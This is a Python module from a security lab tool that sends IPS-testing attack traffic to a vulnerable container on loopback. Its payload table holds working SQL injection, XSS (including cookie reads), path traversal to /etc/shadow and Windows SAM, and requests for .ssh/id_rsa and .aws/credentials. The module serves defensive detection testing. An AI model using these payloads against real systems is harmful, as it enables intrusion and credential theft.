"""Attack traffic against a running lab target, for exercising the IPS.

Why this exists
---------------
`labctl up juice-shop` starts a container and nothing else. The only writer
of the access log was the synthetic traffic simulator, so a *real* target
produced no SIEM data at all -- the dashboard filled up anyway, from the
simulator, which is why the gap went unnoticed. This closes the first half
of it: real requests, over the loopback interface, where the IPS sniffer
captures them as packets and writes detections to its own log, which
`soc-ingest tail` already feeds into the store.

That makes this the first thing in the project that exercises the live
capture path end to end rather than replaying a file.

Safety
------
This sends genuine attack payloads, so the constraints are deliberate and
not configurable:

* **The host is hardcoded to 127.0.0.1.** There is no host argument and no
  environment override. A generator that can be aimed is a scanner; this one
  can only ever reach a service on the loopback interface of the machine
  running it.
* **The port must belong to the target's own container.** The catalog names
  the container port and docker says where that one is published, so it
  cannot be walked across arbitrary services even on loopback.
* **The target must be a labctl container, and running.** Checked before
  anything is sent.

The payloads below are lifted from the IPS signature set, so a detection
proves the whole chain. They are aimed at deliberately vulnerable
applications on your own machine; they are not novel, and nothing here is
more dangerous than the target already is.
"""

from __future__ import annotations

import dataclasses
import http.client
import ipaddress
import time
from collections.abc import Callable, Iterator

from labctl.catalog import Target
from labctl.docker_backend import LOOPBACK, published_bindings

#: Hard ceiling on requests per run, and on rate. These are not tuning knobs
#: for throughput -- they exist so a mistyped --count cannot turn this into a
#: flood against a container that is also being inspected packet by packet.
MAX_COUNT = 2000
MIN_DELAY_SECONDS = 0.02
REQUEST_TIMEOUT_SECONDS = 10.0


@dataclasses.dataclass(frozen=True)
class Payload:
    """One request, the signature it should trip, and that rule's pattern.

    `expects_pattern` is carried alongside the rule name so the payload set
    can be *verified* rather than asserted: a test checks that the pattern
    really appears in the bytes this payload puts on the wire. Without that,
    a payload that no longer matches anything looks identical to one that
    does, and the only symptom is detections quietly never firing.
    """

    label: str
    method: str
    path: str
    #: The rule this payload was written around. NOT a promise about which
    #: rule fires: Aho-Corasick returns the pattern that *ends earliest* in
    #: the payload, so a traversal path carrying `id_rsa` trips
    #: "Path Traversal Dot-Dot" on the `../../` prefix long before it reaches
    #: the credential pattern. Both are true positives; only the label
    #: differs. Reported as the pattern carried rather than the rule
    #: expected, because the latter would be wrong about half the time.
    expects_rule: str
    expects_pattern: str
    body: str | None = None

    def wire(self) -> str:
        """The request text an inspector sees, near enough for verification.

        The IPS reassembles nothing: it matches on a single packet's payload.
        For requests this small that is the request line, the headers and the
        body in one segment, which is what this reproduces.
        """
        text = f"{self.method} {self.path} HTTP/1.1\r\n"
        if self.body is not None:
            text += "Content-Type: application/json\r\n"
        text += "\r\n"
        if self.body is not None:
            text += self.body
        return text


#: Drawn from Configurations/rules.json, and split by a constraint that is
#: easy to miss: **a space terminates the HTTP request line.**
#:
#: The first version of this set ran every payload through `urlencode`, which
#: turned "' OR 1=1--" into "%27+OR+1%3D1--". The matcher does substring
#: comparison on raw packet bytes and does not URL-decode, so almost nothing
#: would have matched -- real traffic, real capture, and zero detections,
#: which would have read as a capture fault.
#:
#: So: patterns without spaces go in the URL raw, and patterns with spaces go
#: in a request body, where spaces are legal. Most HTTP signatures
#: can be reached the first way, the rest only the second.
PAYLOADS: tuple[Payload, ...] = (
    # --- raw in the URL (pattern contains no space) ---
    Payload("sqli-union-encoded", "GET",
            "/rest/products/search?q=1'union%20select%20null,null--",
            "SQL Injection Attempt [2]", "union%20select"),
    Payload("sqli-sleep", "GET",
            "/rest/products/search?q=1'||sleep(5)--",
            "SQL Injection Attempt [12]", "||sleep("),
    Payload("sqli-benchmark", "GET",
            "/rest/products/search?q=1'||benchmark(1000000,md5(1))--",
            "SQL Injection Attempt [13]", "benchmark("),
    Payload("xss-script", "GET",
            "/#/search?q=<script>alert(1)</script>",
            "Cross-Site Scripting (XSS)", "<script"),
    Payload("xss-onerror", "GET",
            "/#/search?q=<img/src=x/onerror=alert(1)>",
            "HTML5 Event Handler Injection", "onerror=alert"),
    Payload("xss-cookie", "GET",
            "/#/search?q=<script>x=document.cookie</script>",
            "Cross-Site Scripting Attempt [7]", "document.cookie"),
    Payload("xss-js-uri", "GET",
            "/#/search?q=javascript:alert(1)",
            "JavaScript Event Handler Injection", "javascript:"),
    Payload("traversal-etc-passwd", "GET",
            "/ftp/../../../../etc/passwd",
            "Password File Access (Linux)", "/etc/passwd"),
    Payload("traversal-dotdot", "GET",
            "/ftp/../../../../etc/shadow",
            "Directory Traversal (Linux)", "/etc/shadow"),
    Payload("traversal-encoded", "GET",
            "/ftp/..%2f..%2f..%2fetc%2fshadow",
            "Path Traversal Attempt [3]", "..%2f..%2f"),
    Payload("traversal-proc", "GET",
            "/ftp/../../../../proc/self/environ",
            "Path Traversal (Absolute Path)", "/proc/self/environ"),
    Payload("traversal-windows", "GET",
            "/ftp/..\\..\\windows\\system32\\config\\sam",
            "Directory Traversal (Windows)", "\\windows\\system32"),
    Payload("secret-id-rsa", "GET",
            "/ftp/../../../../home/user/.ssh/id_rsa",
            "Credential or Secret Exposure [7]", ".ssh/id_rsa"),
    Payload("secret-aws", "GET",
            "/ftp/../../../../root/.aws/credentials",
            "Credential or Secret Exposure [6]", ".aws/credentials"),

    # --- in a request body (pattern contains a space) ---
    Payload("login-sqli-comment", "POST", "/rest/user/login",
            "SQL Injection (Comment-Based)", "' OR 1=1--",
            body='{"email":"\' OR 1=1--","password":"x"}'),
    Payload("login-sqli-boolean", "POST", "/rest/user/login",
            "SQL Injection (Boolean Blind)", "' OR '1'='1",
            body='{"email":"\' OR \'1\'=\'1","password":"x"}'),
    Payload("search-sqli-union", "POST", "/rest/products/search",
            "SQL Injection (Union Based)", "union select",
            body='{"q":"1\' union select null,null--"}'),
    Payload("search-sqli-time", "POST", "/rest/products/search",
            "SQL Injection (Time-Based)", "WAITFOR DELAY",
            body='{"q":"1\'; WAITFOR DELAY \'0:0:5\'--"}'),
    Payload("search-sqli-stacked", "POST", "/rest/products/search",
            "SQL Injection (Stacked Queries)", "; DROP TABLE",
            body='{"q":"1\'; DROP TABLE Users--"}'),
)


@dataclasses.dataclass
class Attempt:
    """What happened to one request."""

    payload: Payload
    status: int | None
    error: str | None = None

    @property
    def delivered(self) -> bool:
        """Whether the bytes reached the server.

        Any HTTP status counts. A 404 or a 500 still crossed the wire, which
        is all the IPS needs -- it inspects packets, not responses. Treating
        a non-200 as failure would under-report delivery and send someone
        hunting a capture problem that does not exist.
        """
        return self.status is not None


def _loopback_port(target: Target) -> int | None:
    """The host port docker publishes the target's first reachable port on."""
    bindings = published_bindings(target)
    for container_port in target.ports:
        for binding in bindings.get(f"{container_port}/tcp", []):
            address, _, host_port = binding.rpartition(":")
            # 0.0.0.0 is what a labctl from before the loopback default left
            # behind. It includes loopback, which is where this connects.
            if address in (LOOPBACK, "0.0.0.0"):
                return int(host_port)
    return None


def resolve_endpoint(target: Target) -> tuple[str, int]:
    """The loopback host and port the target's container really answers on.

    Read back from docker, not taken from the catalog. The catalog says where
    the next `up` will publish; if its port was edited while the container
    kept running, that number belongs to nobody, or to something else on this
    machine, and real attack traffic must not go there. Raises rather than
    guessing for the same reason.
    """
    if not target.ports:
        raise ValueError(f"target {target.name!r} publishes no ports")
    host_port = _loopback_port(target)
    if host_port is None:
        raise ValueError(
            f"docker reports no port of {target.name!r} published on "
            f"{LOOPBACK}. Run `labctl down {target.name}` and then "
            f"`labctl up {target.name}`.")

    # Belt and braces. LOOPBACK is a module constant, so this cannot fail
    # today -- it is here so that if anyone ever makes the host configurable,
    # the attempt fails loudly at this line instead of quietly aiming real
    # attack traffic at someone else's machine.
    if not ipaddress.ip_address(LOOPBACK).is_loopback:
        raise ValueError(f"refusing to attack non-loopback host {LOOPBACK!r}")
    return LOOPBACK, host_port


def send_one(host: str, port: int, payload: Payload,
             opener: Callable[..., http.client.HTTPConnection] | None = None) -> Attempt:
    """Send a single payload. Never raises -- the result carries the outcome.

    A connection error mid-run is information, not a reason to abandon the
    remaining payloads: a container that dies halfway through should produce
    a partial report, not a traceback and no summary at all.
    """
    connect = opener or http.client.HTTPConnection
    conn = None
    try:
        conn = connect(host, port, timeout=REQUEST_TIMEOUT_SECONDS)
        headers = {
            # A recognisable agent, so these are identifiable as the lab's own
            # traffic in a log someone reads later rather than looking like a
            # real intrusion attempt.
            "User-Agent": "labctl-attack/1.0 (lab traffic generator)",
            "Accept": "*/*",
        }
        if payload.body is not None:
            headers["Content-Type"] = "application/json"
        conn.request(payload.method, payload.path, body=payload.body, headers=headers)
        response = conn.getresponse()
        status = response.status
        response.read()
        return Attempt(payload, status)
    except Exception as exc:
        return Attempt(payload, None, error=f"{type(exc).__name__}: {exc}")
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:
                pass


def run(target: Target, count: int = len(PAYLOADS), delay: float = 0.2,
        opener: Callable[..., http.client.HTTPConnection] | None = None,
        sleeper: Callable[[float], None] = time.sleep) -> Iterator[Attempt]:
    """Yield an Attempt per request, cycling the payload set.

    A generator so the CLI can print each line as it happens: a run of a few
    hundred requests that printed nothing until the end would look hung.
    """
    if count < 1:
        raise ValueError("count must be at least 1")
    if count > MAX_COUNT:
        raise ValueError(f"count must be at most {MAX_COUNT}")
    delay = max(float(delay), MIN_DELAY_SECONDS)

    host, port = resolve_endpoint(target)
    for index in range(count):
        if index:
            sleeper(delay)
        yield send_one(host, port, PAYLOADS[index % len(PAYLOADS)], opener=opener)
